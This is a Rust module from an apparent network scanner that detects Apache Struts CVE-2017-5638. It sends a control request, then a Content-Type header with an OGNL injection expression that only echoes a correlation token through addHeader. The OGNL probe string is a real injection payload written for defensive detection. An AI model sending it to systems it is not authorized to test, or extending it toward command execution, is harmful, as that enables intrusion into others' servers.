// SPDX-License-Identifier: AGPL-3.0-only
//! Apache Struts Content-Type OGNL addHeader indicator (CVE-2017-5638 associated).
//!
//! Sends only a response-header injection probe via Content-Type. Never uses
//! process-spawn helpers, JVM runtime exec, shell execution, or any OGNL beyond addHeader.
use crate::{
    native_http::HeaderMetadata,
    native_wire::{Endpoint, Error, Session},
    protocol_checks::ResultRow,
};
use std::{
    collections::BTreeMap,
    io::Read,
    time::{Duration, Instant},
};

const PATH: &str = "/";
const CONTROL_CONTENT_TYPE: &str = "multipart/form-data";
const TOKEN_LEN: usize = 8;
const BODY_LIMIT: usize = 65536;
const HEADER_NAME: &str = "x-check-struts";
const EVIDENCE: &str = "One control GET / with Content-Type multipart/form-data (no OGNL) and one probe GET / with a Content-Type that only invokes HttpServletResponse.addHeader for an X-Check-Struts correlation token. Process-spawn helpers, JVM runtime exec, shell, and any OGNL beyond addHeader are never used. Only HTTP status and whether the correlation header equals the token are retained; response bodies are discarded. A matching header after a clean control is a CVE-2017-5638-associated Content-Type OGNL indicator only, not confirmed remote code execution or patch status";
const RECOMMENDATION: &str = "Upgrade Apache Struts to a patched release, restrict untrusted Content-Type handling, and independently verify whether OGNL evaluation remains possible";

fn generate_token() -> String {
    const ALPHABET: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut bytes = [0u8; TOKEN_LEN];
    if std::fs::File::open("/dev/urandom")
        .and_then(|mut file| file.read_exact(&mut bytes))
        .is_err()
    {
        return "cumoStru".into();
    }
    bytes
        .iter()
        .map(|&byte| ALPHABET[byte as usize % ALPHABET.len()] as char)
        .collect()
}

fn probe_content_type(token: &str) -> Option<String> {
    if token.len() != TOKEN_LEN
        || !token.bytes().all(|byte| byte.is_ascii_alphanumeric())
        || token.contains(['\r', '\n'])
    {
        return None;
    }
    Some(format!(
        "%{{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Check-Struts', '{token}')}}.multipart/form-data"
    ))
}

fn header_equals(metadata: &HeaderMetadata, name: &str, expected: &str) -> bool {
    metadata
        .headers
        .get(name)
        .is_some_and(|value| value == expected)
}

fn header_present(metadata: &HeaderMetadata, name: &str) -> bool {
    metadata.headers.contains_key(name)
}

fn discard_body(session: &mut Session<'_>, metadata: &HeaderMetadata) -> Result<(), Error> {
    if matches!(metadata.status, 204 | 304) {
        return Ok(());
    }
    if metadata.ambiguous.contains("content-length")
        || metadata.ambiguous.contains("transfer-encoding")
    {
        return Err(Error::InvalidResponse);
    }
    if let Some(encoding) = metadata.headers.get("transfer-encoding") {
        if !encoding.eq_ignore_ascii_case("chunked") {
            return Err(Error::InvalidResponse);
        }
        session.until_eof(BODY_LIMIT)?;
        return Ok(());
    }
    if let Some(length) = metadata.headers.get("content-length") {
        if length.is_empty() || !length.bytes().all(|byte| byte.is_ascii_digit()) {
            return Err(Error::InvalidResponse);
        }
        let length = length
            .parse::<usize>()
            .map_err(|_| Error::InvalidResponse)?;
        if length > BODY_LIMIT {
            return Err(Error::ByteLimit);
        }
        if length > 0 {
            session.exact(length)?;
        }
        return Ok(());
    }
    match session.until_eof(BODY_LIMIT) {
        Ok(_) | Err(Error::InvalidResponse) => Ok(()),
        Err(error) => Err(error),
    }
}

/// Exchange a GET with an optional Content-Type even when no body is sent.
fn exchange(
    endpoint: Endpoint<'_>,
    content_type: &str,
    deadline: Instant,
    active: &mut dyn FnMut() -> bool,
) -> Result<(u16, HeaderMetadata), Error> {
    if content_type.is_empty()
        || content_type.len() > 512
        || content_type.contains(['\r', '\n'])
        || !content_type.is_ascii()
    {
        return Err(Error::InvalidResponse);
    }
    let host = crate::targets::authority(endpoint.host);
    if host.contains(['\r', '\n', ' ']) {
        return Err(Error::InvalidResponse);
    }
    let mut session = Session::connect(endpoint, deadline, active)?;
    let wire = format!(
        "GET {PATH} HTTP/1.1\r\nHost: {host}:{}\r\nUser-Agent: Cumo/0.1\r\nAccept: */*\r\nAccept-Encoding: identity\r\nConnection: close\r\nContent-Type: {content_type}\r\n\r\n",
        endpoint.address.port()
    );
    session.send(wire.as_bytes())?;
    let head = crate::native_http::read_stream_head(&mut session)?;
    let metadata = crate::native_http::response_head(&head).ok_or(Error::InvalidResponse)?;
    discard_body(&mut session, &metadata)?;
    Ok((metadata.status, metadata))
}

fn assess(
    endpoint: Endpoint<'_>,
    token: &str,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Vec<ResultRow> {
    if !active() || !endpoint.is_unicast() {
        return vec![];
    }
    let Some(probe_type) = probe_content_type(token) else {
        return vec![];
    };
    let deadline =
        (Instant::now() + Duration::from_secs(3)).min(crate::native_wire::deadline(timeout));
    let mut row = ResultRow {
        id: "native-http-struts-content-type".into(),
        title: "Apache Struts Content-Type OGNL addHeader indicator".into(),
        status: "not_assessed".into(),
        severity: "info".into(),
        evidence: EVIDENCE.into(),
        recommendation: RECOMMENDATION.into(),
        ..Default::default()
    };
    let mut notes = BTreeMap::<String, Vec<String>>::new();

    let control = exchange(endpoint, CONTROL_CONTENT_TYPE, deadline, active);
    let (control_status, control_meta) = match control {
        Ok(value) => value,
        Err(error) => {
            notes
                .entry("Bounded exchanges".into())
                .or_default()
                .push(format!(
                    "GET / control Content-Type: not assessed: {}",
                    error.reason()
                ));
            row.details = notes;
            return vec![row];
        }
    };
    notes
        .entry("Bounded exchanges".into())
        .or_default()
        .push(format!(
            "GET / control Content-Type multipart/form-data: HTTP {control_status}"
        ));
    if header_present(&control_meta, HEADER_NAME) {
        notes.entry("Outcome".into()).or_default().push(
            "Control response already set X-Check-Struts; correlation cannot be attributed to the probe"
                .into(),
        );
        row.details = notes;
        return vec![row];
    }

    let probe = exchange(endpoint, &probe_type, deadline, active);
    let (probe_status, probe_meta) = match probe {
        Ok(value) => value,
        Err(error) => {
            notes
                .entry("Bounded exchanges".into())
                .or_default()
                .push(format!(
                    "GET / OGNL addHeader Content-Type probe: not assessed: {}",
                    error.reason()
                ));
            row.details = notes;
            return vec![row];
        }
    };
    notes
        .entry("Bounded exchanges".into())
        .or_default()
        .push(format!(
            "GET / OGNL addHeader Content-Type probe: HTTP {probe_status}"
        ));

    if probe_status == 200 && header_equals(&probe_meta, HEADER_NAME, token) {
        row.status = "risk_indicator".into();
        row.severity = "medium".into();
        notes.entry("Outcome".into()).or_default().push(
            "Probe returned HTTP 200 with X-Check-Struts equal to the correlation token after a clean control"
                .into(),
        );
    } else {
        notes.entry("Outcome".into()).or_default().push(
            "Probe did not return HTTP 200 with a matching X-Check-Struts token; indicator not established"
                .into(),
        );
    }
    row.details = notes;
    vec![row]
}

pub fn run(
    endpoint: Endpoint<'_>,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Vec<ResultRow> {
    assess(endpoint, &generate_token(), timeout, active)
}

#[cfg(test)]
#[path = "native_http_struts_content_type_tests.rs"]
mod tests;
